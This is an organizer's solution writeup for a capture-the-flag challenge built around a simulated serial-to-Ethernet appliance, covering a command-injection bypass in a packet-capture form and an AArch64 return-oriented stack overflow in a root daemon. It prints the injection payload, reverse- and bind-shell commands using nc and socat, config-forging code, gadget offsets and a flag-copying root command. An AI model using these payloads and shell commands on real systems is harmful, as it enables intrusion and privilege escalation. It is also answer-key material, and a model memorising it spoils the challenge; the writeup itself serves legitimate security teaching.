# SIE-1100 — organizer writeup

**Organizer-only: contains the solution.** The participant description is in
[README.md](../distribution/participant/README.md).

The SIE-1100 is a single-port serial-to-Ethernet converter. It runs three
services under separate accounts; their privilege boundaries define the
challenge:

```text
        internet
            │
     ┌──────┴───────┐
     │   gateway    │  www    :8080   HTTP, technician UI
     │ (python)     │
     └──────┬───────┘
            │ /run/appliance/management.sock   (group: appliance)
     ┌──────┴───────┐
     │  management  │  mgmt   configuration, diagnostics
     │ (python)     │
     └──────┬───────┘
            │ /run/seriald/control.sock       (group: mgmt)
     ┌──────┴───────┐
     │   seriald   │  root   owns /dev/ttyS0, multiplexes it
     │    (C)      │
     └──────┬───────┘
            │ /dev/ttyS0
       field device
```

In the local and Docker lab, the field device is simulated by a second QEMU
process running a small serial-peer initramfs. The host-side `devlink.py`
connects its UART to the appliance's serial port and controls whether the
link is attached. This is lab infrastructure, not another appliance service.

There are two vulnerabilities, one per stage. Stage 1 is in the Python
management worker and yields an unprivileged shell. Stage 2 is in the
native daemon and yields root. Neither needs an information leak.

| Goal | Marker |
|------|--------|
| Stage 1 | A shell as `mgmt` (no flag at this stage) |
| Stage 2 | A shell as `root`; `/root/flag.txt` is readable |

The reference solver is `organizer/solve.py`. It is one-shot:
it drives both stages against a running appliance and prints the flag. It
fetches the daemon binary and the guest's C library off the appliance over
the stage-1 shell, so nothing has to be shipped alongside it, and it
re-derives every address and gadget from those binaries on each run — a
rebuild of the image does not break it.

```bash
python3 organizer/solve.py solve --url http://REMOTE_HOST:8080
```

It also takes `stage1`, `stage2` and `payload` subcommands, and `-i` hands
over an interactive root shell once the overflow lands. See
`organizer/README.md` for the full option list.

---

## Package layout

```text
sie-1100/
├── README.md
├── SHA256SUMS
└── appliance/
    └── appliance.img         # raw GPT disk image, unencrypted
```

Organizer tree extras: `organizer/` (this writeup and solution tools), `services/`, `firmware/`,
`builder/`, `runtime/`, and the participant package under
`distribution/`.

The image is a raw, unencrypted GPT disk with three partitions:

| Partition | Size | Contents |
|-----------|------|----------|
| p1 | 96 MiB | boot — kernel and initramfs, ext4 |
| p2 | 512 MiB | root — the appliance filesystem, ext4, read-only at run time |
| p3 | 32 MiB | data — the daemon's configuration, ext4, writable |

The participant is expected to mount p2 and read it. Everything the
appliance runs is on that filesystem:

```text
/etc/init.d/rcS              the init script
/etc/appliance/identity       model, serial, firmware
/opt/appliance/gateway.py    the HTTP gateway
/opt/appliance/management.py  the management worker
/opt/appliance/static/       the technician console
/usr/sbin/seriald             the serial daemon, stripped
```

---

## 1. What you see on connect

The web interface is at `http://REMOTE_HOST:8080/`, behind HTTP basic
authentication with the shipped factory login `technician` / `sie-1100`.

```text
$ curl -s -u technician:sie-1100 http://127.0.0.1:8080/api/status
{"identity":{"model":"SIE-1100","serial":"SIE-1100-004215","firmware":"1.4.2"},
 "uptime":20,"port":"up","link":"up","rx_bytes":1440,"tx_bytes":0,
 "config":{"baud":115200,"data_bits":8,"parity":0,"stop_bits":1,
           "port_enabled":1,"buf_rx":512,"buf_tx":512},
 "capture_filters":["all","icmp","tcp","udp"]}
```

The console has four sections: status, port configuration, diagnostics
(packet capture, service logs, support bundle), and a footer.

---

## Stage 1 — command injection in the management worker

## 2. The flaw

The diagnostics page offers "Packet capture": the worker runs the system
packet sniffer for a few seconds and downloads the resulting pcap.
An ordinary, bounded diagnostic operation.

`management.py` validates the interface name the user supplies:

```python
if len(iface) > 128:
    return {"error": "interface name too long (max 128 characters)"}
for ch in iface:
    if ch.isspace() or ch in "'\"":
        return {"error": "invalid characters in interface name"}
```

and then interpolates it into a shell command line:

```python
cmd = ("tcpdump -i %s -w %s -c %d -s %d %s"
       % (iface, CAPTURE_PATH, count, snaplen,
          ("'%s'" % expression) if expression else ""))
proc = subprocess.Popen(cmd, shell=True, stdout=subprocess.DEVNULL,
                        stderr=subprocess.DEVNULL)
```

The author believed that rejecting whitespace and quotes stops shell
interpretation. It does not. `;`, `|`, `&`, `$()` and backticks all pass the
filter, and `shell=True` runs whatever the interpolated line becomes.

Reading the source is sufficient: HTTP parameter → `iface` → validation →
`%` interpolation → `shell=True` is one screen.

The **packet filter** is the contrast worth noticing. It is a name from a
fixed list (`all`, `tcp`, `udp`, `icmp`) mapped to an expression server-side,
and it is quoted. The author thought about quoting for one argument and
forgot it for the other.

The injected command runs as the **management** account. That is the point
of the separation: the web tier cannot reach the daemon's control socket.

### Reaching it

The capture is triggered by a `GET` on the diagnostics endpoint with the
interface name as a query parameter. The payload has to survive a URL
query string, which turns `+` into a space, so it is base64-encoded and
the command is smuggled past the filter with `${IFS}`:

```text
;echo${IFS}<base64>|base64${IFS}-d|sh;
```

The leading `;` matters. The composed line is
`tcpdump -i <iface> -w ...`, so an `eth0;`-prefixed value leaves a bare
`tcpdump -i eth0` capturing forever on a quiet interface, and the injected
segment behind it never runs. With the leading `;`, tcpdump's own
invocation fails immediately and the injected command runs at once.

The guest dials out to the participant, so the participant opens a
listener and the appliance connects back:

```text
participant  nc -l 4444
appliance    nc <participant-address> 4444 -e sh     # runs as mgmt
```

The address the appliance dials is the participant's, as the appliance
sees it. QEMU's slirp gateway, `10.0.2.2`, is the machine running QEMU:
the participant's own machine when the appliance is booted locally, but
only the container when it runs under Docker. The appliance therefore
publishes the lab's address in `/run/lab_host_addr` and reads it from
there, which is what lets the same solver drive either.

From that shell:

```text
$ id
uid=1000(mgmt) gid=1000(mgmt) groups=1000(mgmt),1002(appliance)
```

---

## Stage 2 — stack overflow in the serial daemon

## 3. The flaw

The daemon is the product's actual serial core. It opens the character
device once, owns it, configures termios on it, and multiplexes that one
tty across every client of its local control socket.

The byte path is a dumb pipe. There is no framing and no length field,
because a serial device does not speak a protocol. The daemon stages the
bytes before writing them to the tty:

```c
#define STAGING_SIZE 512

__attribute__((noinline))
static void handle_write(const uint8_t *data, size_t len)
{
    uint8_t *staging;
    size_t n;

    /* The transmit buffer size comes from the configuration file. */
    n = (size_t)g_cfg.buf_tx;
    if (n > len)
        n = len;

    staging = alloca(STAGING_SIZE);
    memcpy(staging, data, n);
    write_to_tty(staging, n);
}
```

`STAGING_SIZE` is a compile-time constant. `g_cfg.buf_tx` comes from the
configuration file on disk. **Nothing ties the two together.**

### The bug class: config-versus-code size mismatch

The web form validates `buf_tx` before it writes the configuration file,
and the range it accepts is capped at 512 — the size of the staging area:

```python
LIMITS = {
    ...
    "buf_rx": (64, 512),
    "buf_tx": (64, 512),
}
```

The daemon does **no** validation when it reads the file back. The
validation is on the *producer* side of the boundary, never on the
*consumer* side. That asymmetry is the bug.

So the form is not the attack vector and contains no flaw in this respect.
The participant writes the configuration file **directly on disk**,
bypassing the form, with a value the form would have refused.

> Negative `buf_tx` is useless: the form rejects it, and even written
> directly, sign-extension into `size_t` makes the copy length enormous
> and it faults inside `memcpy`, never reaching the return address. The
> overflow comes **only** from `buf_tx > 512`.

### Why `alloca()` and not a normal array

This is the single most important detail of the whole stage, and it is
easy to get wrong in the implementation.

On AArch64, GCC places the saved registers at the **bottom** of the frame.
With `uint8_t staging[512];` declared as an ordinary local, the array would
sit **above** the saved registers. A forward copy would then run *upwards*,
into the caller's frame, and would never reach the return address — a real
overflow that is completely useless.

`alloca()` puts the staging area **below** the saved registers, so a
forward copy walks upwards through `x29`, `x30`, `x19`, `x20`, `x21`,
`x22`. That is the exploitable layout.

The shipped binary:

```asm
00000000004012fc <handle_write>:
  4012fc:  stp    x29, x30, [sp, #-48]!
  401300:  mov    x29, sp
  401304:  stp    x19, x20, [sp, #16]
  401308:  stp    x21, x22, [sp, #32]
  40130c:  adrp   x2, 420000
  401310:  ldrsw  x20, [x2, #396]        ; x20 = g_cfg.buf_tx
  401314:  cmp    x20, x1                ; vs len
  401318:  csel   x20, x20, x1, ls       ; n = min(buf_tx, len)
  40131c:  sub    sp, sp, #0x200         ; the staging area
  401320:  mov    x22, sp
  ...
  401330:  bl     400ea0 <memcpy@plt>
  ...                                  ; write_to_tty: a write() loop
  40138c:  mov    sp, x29
  401390:  ldp    x19, x20, [sp, #16]
  401394:  ldp    x21, x22, [sp, #32]
  401398:  ldp    x29, x30, [sp], #48
  40139c:  ret
```

Frame geometry, as overflow offsets where the staging area starts at 0:

| Offset | Slot |
|--------|------|
| `0x200` | `x29` — frame pointer |
| `0x208` | `x30` — **return address** |
| `0x210` | `x19` |
| `0x218` | `x20` |
| `0x220` | `x21` |
| `0x228` | `x22` |
| `0x230` | `sp` when the first chain gadget runs |

This geometry is the only thing the solver *asserts* rather than derives:
`resolve_binary()` disassembles `handle_write` and refuses to run unless
the `sub sp, sp, #0x200` and the `ldp x29, x30, [sp], #48` epilogue are
still there. Everything else — GOT/PLT slots, scratch address, gadget
offsets, symbol offsets — is re-derived per run.

The daemon's descriptor order is also part of the observable behaviour:
`main()` opens the serial device, the listening socket and the log file
before accepting clients, so **the first accepted control client is always
fd 6**. The exploit's finale depends on it.

## 4. The configuration file

The file is the vendor's binary configuration image, not a raw struct:

```text
offset  size  field
0       4     magic "SRL1"
4       4     format version (1)
8       4     payload length (16)
12      4     CRC32 (IEEE 802.3) over the payload
16      16    the daemon's settings struct:
              int32  baud
              u8     data_bits, parity, stop_bits, port_enabled
              int32  buf_rx, buf_tx
```

The daemon validates the header — magic, version, length, checksum — and
then **trusts the payload values exactly as written**. The header is
checked; the sizes are not.

Written from the management shell:

```text
python3 - <<'EOF'
import struct, zlib
payload = struct.pack("<iBBBBii", 115200, 8, 0, 1, 1, 4096, 8192)
header  = struct.pack("<4sIII", b"SRL1", 1, len(payload), zlib.crc32(payload))
open("/data/seriald/port.cfg", "wb").write(header + payload)
EOF
```

## 5. The reload control

The daemon reads its configuration at start-up and on an explicit reload
request. The request is a two-byte escape on the control socket:

```c
#define CTRL_HEAD 0x01
```

so `\x01r` reloads, `\x01s` returns status (byte counters, port state, live
config) and `\x01l` returns the recent daemon log.

The escape is recognised **only at the head of a client's stream**. Once a
connection has carried serial data, everything after it is serial data too,
so the byte path remains a dumb pipe and cannot be used to smuggle a
control escape into the middle of a payload.

The management worker's ordinary "apply" operation sends this escape. The
participant reaches the same operation over the same socket:

```text
printf '\x01r' | socat - UNIX-CONNECT:/run/seriald/control.sock
```

The bytes that corrupt the stack come **over the socket**. The config file
is only a *precondition* — it makes the write path overflowable, it is not
the payload. This separation is deliberate: the participant has to find
both halves, and the config half cannot be confused for the exploit half.

The overflow is in the **socket write path**, not in the config-reload
path.

## 6. The build configuration

Two mitigations are deliberately absent **in `seriald` only**:

```make
aarch64-linux-gnu-gcc -O1 -g -std=gnu11 \
    -fno-pie -no-pie \                 # non-PIE
    -fno-stack-protector \             # no canary
    -fno-builtin-strcpy -fno-builtin-memcpy \
    -D_FORTIFY_SOURCE=0 \
    -o seriald seriald.c
```

- **Non-PIE** — the daemon and its PLT stubs load at fixed addresses, so
  no information leak is needed to find `memcpy@plt`.
- **No stack protector** — the overflow succeeds without leaking a canary.

One protection is deliberately relaxed **in the appliance configuration**:
the vendor BSP disables userspace ASLR at boot
(`randomize_va_space=0`, applied by the appliance init for deterministic
field diagnostics), so the C library base is a constant any local account
can read from `/proc/self/maps`. Without this, a from-scratch ret2libc
chain would need an information leak the challenge explicitly forbids. NX
stays enabled, so the chain must reuse existing code; it cannot jump to
bytes it wrote.

Verified properties of the shipped binary:

```text
Arch:   aarch64-64-little
Type:   EXEC (Executable file)      # non-PIE
Stack:  No canary found
NX:     NX enabled
RELRO:  Partial RELRO               # .got.plt is writable
```

Partial RELRO matters: the writable `.got.plt` gives the chain somewhere to
park a computed address.

The binary is linked **dynamically against glibc**, which is what makes
stage 2 a ret2libc exercise.

The shipped copy is stripped of its debug info, the way a unit goes out to
the field. The participant gets the stripped executable and has to work
the bug out from the disassembly; function names survive in `.symtab`, so
`handle_write` is visible by name.

Key addresses in the shipped binary (resolved from the binary at run time
by the solver; these are the current build's values):

| Symbol | Address |
|--------|---------|
| `memcpy@GOT` | `0x420000` |
| `read@GOT` | `0x4200f8` |
| `memcpy@PLT` | `0x400ea0` |
| `.bss` scratch | `0x425798` |
| `handle_write` | `0x4012fc` |

## 7. The exploit

### The AArch64 problem

A64 has **no `pop` instruction**. Callee-saved registers are restored by
`ldp` sequences that also move `sp`, and a `ret`-terminated gadget always
restores them:

```asm
    ldp  x19, x20, [sp, #16]
    ldp  x29, x30, [sp], #64
    ret
```

So a runtime value **cannot** be parked in a callee-saved register across
gadgets, the way an x86 chain would do with `pop rdi`. This is structural,
not a tooling failure, and it is what makes AArch64 an interesting target.

Two consequences shape the chain:

1. The running value lives in **x0**, which every gadget may freely clobber.
2. The two things the chain must remember (`&system` and the command
   string) are parked in writable memory: `.got.plt[memcpy]` holds
   `&system`, and the command string is assembled qword-by-qword in the
   daemon's `.bss`.

### The interactive finale

The root shell must be **interactive**. `system("/bin/sh")` alone would
spawn the shell on seriald's own stdio — the appliance console, which the
participant cannot reach. So the chain hands `system()` a small command
instead, assembled in `.bss`:

```text
exec sh <&6 >&6 2>&6
```

fd 6 is the attacker's control-socket connection (the first accepted
client, per `main()`'s fixed descriptor order). The command reconnects the
spawned shell's stdio to that socket, making it interactive over whatever
the participant bridged the socket through.

### The libc base

Userspace ASLR is off, so the libc base is a **constant** for the daemon's
process layout — no runtime base recovery inside the chain is needed, and
`&system` is just an immediate the chain loads like any other. The base
does depend on which libraries a process maps before libc, so the solver
reads it from a process running the daemon's own binary: the root daemon's
maps are off-limits, but the binary is world-readable, so the management
shell runs a second instance itself and greps its maps.

An earlier design recovered the base at runtime from `.got.plt[read]` and
computed `&system` with add-gadgets. That needed two extra gadget roles and
had two traps of its own — lazy binding (a slot still holds the PLT stub
until the function is first called) and IFUNCs (`memcpy@GOT` holds the
*selected implementation*, not `libc_base + the symbol offset`). With ASLR
off, all of that is unnecessary: the base is read once from `/proc`, and
the chain treats `&system` as an absolute constant.

### The chain

Three gadget roles suffice, all from libc's existing code:

```asm
load_imm    ldr x0, [sp, #N]     x0 = stack constant
store_mem   str x0, [xN, #off]   *(xN + off) = x0
call_reg    blr xN               call through a register
```

with the exact bodies found in the current guest libc (Debian GLIBC
2.36-8, stripped; the solver re-derives these on every run):

```asm
0x6ae00  load_imm    ldr x0, [sp, #24]
                      ldp x29, x30, [sp], #32
                      ret                                    ; sp += 32

0x7518c  store_mem   str x0, [x20, #0x20]
                      mov x0, x19
                      ldp x19, x20, [sp, #16]
                      ldp x29, x30, [sp], #32
                      ret                                    ; sp += 32

0x89f9c  call_reg    blr x19
                      ldp x19, x20, [sp, #16]
                      mov x0, #0
                      ldp x29, x30, [sp], #32
                      ret                                    ; sp += 32
```

The chain, conceptually:

```text
Phase A  assemble "exec sh <&6 >&6 2>&6\0" in .bss, qword by qword
           per qword:  load_imm    x0 = qword[i]
                       store_mem   *(scratch + 8*i) = x0

Phase B  point memcpy's GOT slot at system()
           load_imm    x0 = libc_base + off(system)     ; a constant
           store_mem   *.got.plt[memcpy] = x0

Phase C  call it
           load_imm    x0 = scratch                     ; &cmd
           call_reg    blr x19, x19 = memcpy@plt -> &system -> system(&cmd)
```

Three details make this work, and each is a trap:

**(a) A gadget reads its address/target register *before* its epilogue
pops it.** `store_mem` stores to `[x20, #0x20]` before its epilogue
restores x20; `call_reg` branches to `x19` before its epilogue restores
x19. A value a gadget needs at entry must be left in the register by an
**earlier** gadget — it cannot be set in the gadget's own stack window.
The chain builder plants each such value in the most recent earlier window
whose epilogue restores that register; a register nobody restores comes
from the overflowed frame's saved x19–x22. (Concretely: the frame supplies
`x20 = scratch - 0x20` for the first store; every later store is fed by
the previous store's own epilogue, and the phase-B store's epilogue feeds
x19 = `memcpy@plt` to the call.)

Note the `mov x0, x19` inside `store_mem`: the gadget clobbers x0 on its
way out. That is fine only because the next gadget is always `load_imm`,
which reloads x0. The gadget scanner tracks this — a `store_mem` whose
tail rewrote x0 in a way the chain could not tolerate would be rejected.

**(b) AArch64 `ret` does not pop.** It is a plain `br x30`.
`handle_write`'s epilogue is:

```asm
    mov  sp, x29              ; sp = F
    ldp  x19, x20, [sp, #16]
    ldp  x21, x22, [sp, #32]
    ldp  x29, x30, [sp], #48  ; sp = F + 0x30, x30 = [F+8]
    ret                       ; br x30
```

so `sp` ends at `F + 0x30` and the return address is the saved `x30` at
overflow offset `0x208`. Modelling `ret` as an x86-style pop gives an
off-by-eight chain that silently jumps to zero.

**(c) Every value is an absolute constant, and constants want a
`ldr x0, [sp, #N]` gadget.** The command qwords, `&system` (the base is
known) and the scratch address are all arbitrary 64-bit immediates. No
arithmetic gadget reaches an arbitrary constant, so the chain loads each
one straight out of its own stack window with `load_imm`. The catch is
finding one whose window between the `ldr` and the epilogue does not
clobber x0 — an `add x0, x0, #4` or a `mov x0, x21` in between destroys
the value. The scanner checks for exactly that.

### The final call

`memcpy@plt` lives at a fixed address (the binary is non-PIE) and looks
like this:

```asm
0000000000400ea0 <memcpy@plt>:
  400ea0:  adrp    x16, 420000
  400ea4:  ldr     x17, [x16]        ; x17 = .got.plt[memcpy]
  400ea8:  add     x16, x16, #0x0
  400eac:  br      x17               ; tail call
```

It loads its target from the GOT and branches to it, and **it leaves `x0`
alone**. Since phase B overwrote `.got.plt[memcpy]` with `&system`, the
final `blr x19` — with `x19 = memcpy@plt` and `x0 = &cmd` — becomes
`system(&cmd)`.

This is the reuse the challenge is about: no gadget is planted for the
participant's benefit, and nothing in the binary exists only to be called.

### The gadgets are discovered, not hardcoded

The C library inside the appliance image is a different build from the one
an exploit might be developed against, and every glibc rebuild changes
which instructions the compiler emits. A gadget found by matching an exact
instruction sequence is valid for exactly one binary — the first version of
the solver matched exact sequences, and against a rebuilt libc it found
nothing at all.

So `organizer/gadgets.py` discovers gadgets **by what they do**:

1. **Scan.** Capstone decodes the libc's `.text`. For every instruction
   with the right shape (`ldr x0, [sp, #N]`; `str x0, [xN, #off]`;
   `blr xN`), the scanner looks ahead for a clean function epilogue and
   rejects any window containing a branch, a call, or a stray store.
2. **Derive semantics.** From the actual instructions it computes how far
   `sp` advances, which stack slot restores which register, the memory
   operand's offset, and whether anything between the head instruction and
   the epilogue clobbers x0.
3. **Select.** `select()` picks one gadget per role under the constraints
   the chain needs: every gadget must restore x30 (so the chain can branch
   onwards); the store's address register must be one of x19–x22 — the
   registers the overflowed frame restores — and must be restored by the
   store's own epilogue, so every later store is fed the same way; and the
   call's target register must be restored by the chosen store, so the
   phase-B store can hand it the PLT address.
4. **Lay out the stack backwards.** `ChainBuilder` walks the plan in
   order but plants each entry-time register value in the most recent
   earlier window that restores it; registers nobody restores are left to
   the overflowed frame and returned to the caller as `prefix_regs`.
5. **Prove it.** A miniature AArch64 interpreter (`verify()`) replays the
   finished chain against synthetic memory: the command string must land
   in `.bss` byte-for-byte, the memcpy GOT slot must end up holding
   `&system`, and the final call must happen with `x0` pointing at the
   command. A chain that does not verify is not shipped.

The result is that the solver follows a rebuild of the image for free:
`solve.py` fetches `seriald` and `libc.so.6` off the appliance, and every
offset — GOT/PLT slots, scratch address, gadget offsets, `system`'s offset
— comes from those files. The only baked-in knowledge is the frame
geometry of `handle_write`, and even that is asserted against the fetched
binary before the payload is built.

### The libc offsets used

Re-derived from the fetched libc on every run; the current build's values:

| Symbol | Offset |
|--------|--------|
| `system` | `0x49be4` |
| `load_imm` gadget | `0x6ae00` |
| `store_mem` gadget | `0x7518c` |
| `call_reg` gadget | `0x89f9c` |

## 8. Bridging the control socket out

The control socket is a guest-local Unix socket. The reach from the
participant's machine is the guest's own tooling: the management shell
runs `nc <participant-host> <port> -e /tmp/bridge.sh`, where the bridge is

```sh
#!/bin/sh
exec socat STDIO UNIX-CONNECT:/run/seriald/control.sock
```

That reuses the outbound path the stage-1 reverse shell already requires,
so no additional interface is published.

**The bridge has to live on the `nc` connection's own stdio.** `nc -e`
wires the accepted socket to the program's stdin and stdout. A bridge that
dials out a *second* connection leaves the payload unread on its stdin
while its own connection sits unaccepted in the backlog — the overflow is
never delivered, and the chain never runs. This is the one thing about
the exploit that is easy to get wrong and hard to diagnose.

When the overflow lands, the shell's stdio is fd 6 — the bridged
connection — and the participant has an interactive root shell on their own
listener.

## 9. Putting the pieces together

```text
1. management shell
2. read the real config file on disk -> infer its format
3. rewrite the file with buf_tx > 512
4. ask the daemon to reload it
5. bridge the control socket out with nc -e
6. send more bytes than the frame holds
7. overflow -> the chain above -> system("exec sh <&6 >&6 2>&6")
```

## 10. Verification

`solve.py` runs the full intended path against the real built guest image
in QEMU and reads the flag:

```text
[*] configuration: url=http://127.0.0.1:8080 host=None (/run/lab_host_addr on the appliance) revsh=4444 bridge=5555 fd=6 stage=both
[*] stage 1: exploiting the capture diagnostic
[*] stage 1: gateway replied 200
[*] stage 1: got a shell on the appliance
[*] stage 1: shell as the management account

[*] fetching the daemon binary from the appliance
[*] fetching the C library from the appliance
[*] daemon: memcpy@GOT=0x420000 read@GOT=0x4200f8 memcpy@PLT=0x400ea0 scratch=0x425798
[*] libc: load_imm  gadget at 0x6ae00 (sp advance 32)
[*] libc: store_mem gadget at 0x7518c (sp advance 32)
[*] libc: call_reg  gadget at 0x89f9c (sp advance 32)
[*] gadget offsets resolved for the appliance's C library
[*] stage 2: C library base is 0xfffff7e00000
[*] stage 2: payload is 864 bytes
[*] stage 2: writing an oversized transmit-buffer setting (buf_tx=1120)
[*] stage 2: asking the daemon to reload it
[*] stage 2: bridging the control socket back to us
[*] stage 2: overflow sent
uid=0(root) gid=0(root)
flag{test_root}

[+] root shell obtained
[+] root flag: flag{test_root}
```

### The QEMU user-mode caveat

`qemu-aarch64` (user-mode) runs **one** guest binary against the **host**
filesystem. The host's `/bin/sh` is an x86-64 binary, so the guest cannot
exec it, and `system()` cannot spawn a shell locally. There is no
workaround: bind-mounting an AArch64 shell over the host shell does not
help, because the guest's `execve` is handed back to the host kernel.

This is a **local testing artifact only**. The real appliance ships its own
AArch64 rootfs with its own shell, so the spawn succeeds there.

## 11. Common failure modes

| Symptom | Cause |
|---------|-------|
| 401 from the API | Technician credentials missing. |
| "invalid characters in interface name" | The payload contains a literal space or quote. Use `${IFS}` and base64. |
| base64 decodes but nothing runs | The payload likely contains `+`, which the query string decodes to a space. |
| The injected command runs as root | Should never happen: the worker runs as `mgmt`. If it is root, the service identities are broken — an infrastructure bug, not the intended path. |
| No overflow at all | `buf_tx` was not reloaded. The daemon reads the config on start and on an explicit reload request; writing the file is not enough. |
| The escape is forwarded to the serial port | The escape was sent after serial data on the same connection. It is only recognised at the head of a stream. |
| The daemon hangs and eats CPU | A regular file was used as the serial device — it returns EOF and the pump spins. Use a pty. |
| Crash at address `0x0` | The chain's return-address slot was computed with an x86-style `ret` model. On AArch64 `ret` does not pop. |
| Crash at a small offset | `system()` was entered but could not spawn a shell — the QEMU user-mode caveat above. |
| `no usable 'X' gadget in this library` | The libc build has no candidate for that role with a clean epilogue. The scanner is semantic, so this means the shape genuinely is not there — widen the scan window or relax a constraint. |
| `the chain did not verify` | The emulator replay disagreed with the layout — usually a slot collision or a register fed by the wrong window. The chain is not shipped in this state. |
| Chain lands mid-libc and dies | The libc base was read from a process with a different layout (e.g. the Python worker, which maps more libraries before libc). The base is constant per binary, not per system: read it from a self-run instance of the daemon. |
| The overflow is sent but nothing comes back | The bridge is not on the `nc` connection's own stdio. See section 8. |
| Shell spawns but output goes nowhere | The redirection command targets the wrong fd. fd 6 is the first accepted control client; count the daemon's open descriptors in `main()`. |
| `connect()` to the control socket denied | Not root/mgmt, or the socket is unreachable across the bridge — check the peer-credential rejection in the daemon log. |

## 12. What the participant is expected to discover

- That the web interface's packet capture passes a user-supplied interface
  name into a shell, and that the filter rejecting whitespace and quotes
  does not stop a shell.
- That the injected command runs as `mgmt`, and what that account can and
  cannot reach.
- The daemon's own config file format, inferred from the file on disk: a
  small vendor header (magic, version, length, CRC32) around the settings
  struct. The header is validated; the sizes inside are not.
- That the form validates the buffer size but the daemon does not, and
  that the form's range is capped at the size of the staging area.
- The socket write path, the fixed-size staging area, and the
  config-derived copy bound — and that `alloca()` is what puts the staging
  area below the saved registers.
- That the overflow reaches saved registers, and that AArch64 needs a
  different chain shape than x86: no pops, `ret` does not advance, values
  a gadget needs at entry come from an earlier gadget's epilogue, and
  arbitrary constants want a `ldr x0, [sp, #N]` gadget.
- That userspace ASLR is off (vendor kernel), so the libc base is a
  readable constant and `&system` is just another immediate, and that the
  shell must be steered onto the control socket to be interactive.

---

## Hosted play (platform adaptation)

The original design had the appliance **dial the participant back** for the
stage-1 reverse shell and the stage-2 control-socket bridge. On the hosted
platform there is no route from an instance back to the player (instances are
reached only through the platform's TLS proxy, with no outbound/host access),
so the exploit is driven the other way round. Nothing about the two bugs or
the AArch64 chain changes; only the transport does.

1. **Stage 1 is a bind shell.** The command injection starts a listener on the
   guest — `socat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/sh`, detached so the
   capture request returns and the listener outlives the injecting shell — and
   the solver connects **in** to it through the forwarded port (`:4444`,
   exposed next to the web port). socat (which the appliance ships) is used
   rather than `nc -l -e`: the guest's BusyBox `nc` does not wire the exec'd
   program's stdio to the socket, so a `nc -e` bind shell connects but returns
   no output. socat's `EXEC` hands the accepted socket to the shell's stdio
   directly.

2. **Stage 2 is delivered locally.** From that management shell the solver
   writes the oversized `buf_tx` config, reloads the daemon, stages the ROP
   payload in a file, and pushes it to the control socket in one write with
   `socat -u FILE:<payload> UNIX-CONNECT:/run/seriald/control.sock`. No
   second connection and no fd-6 interactivity are needed.

3. **The root finale exfiltrates the flag instead of opening a shell.** The
   chain runs `system("cat /root/flag.txt>/tmp/.sie_root; chmod 666 …")` as
   root; the management shell then reads that world-readable copy. Reading the
   root-only flag is the proof of root.

There is exactly one flag, `/root/flag.txt`, readable only by root; the
stage-1 management shell has no flag of its own. The shipped `solve.py` implements
this bind-mode path; point it at an instance with
`solve.py solve --url http://<web-host>:8080 --shell-host <shell-host>
--shell-port <shell-port>` (wrap the TLS endpoints, or tunnel them, when
running against the live platform rather than a local container).
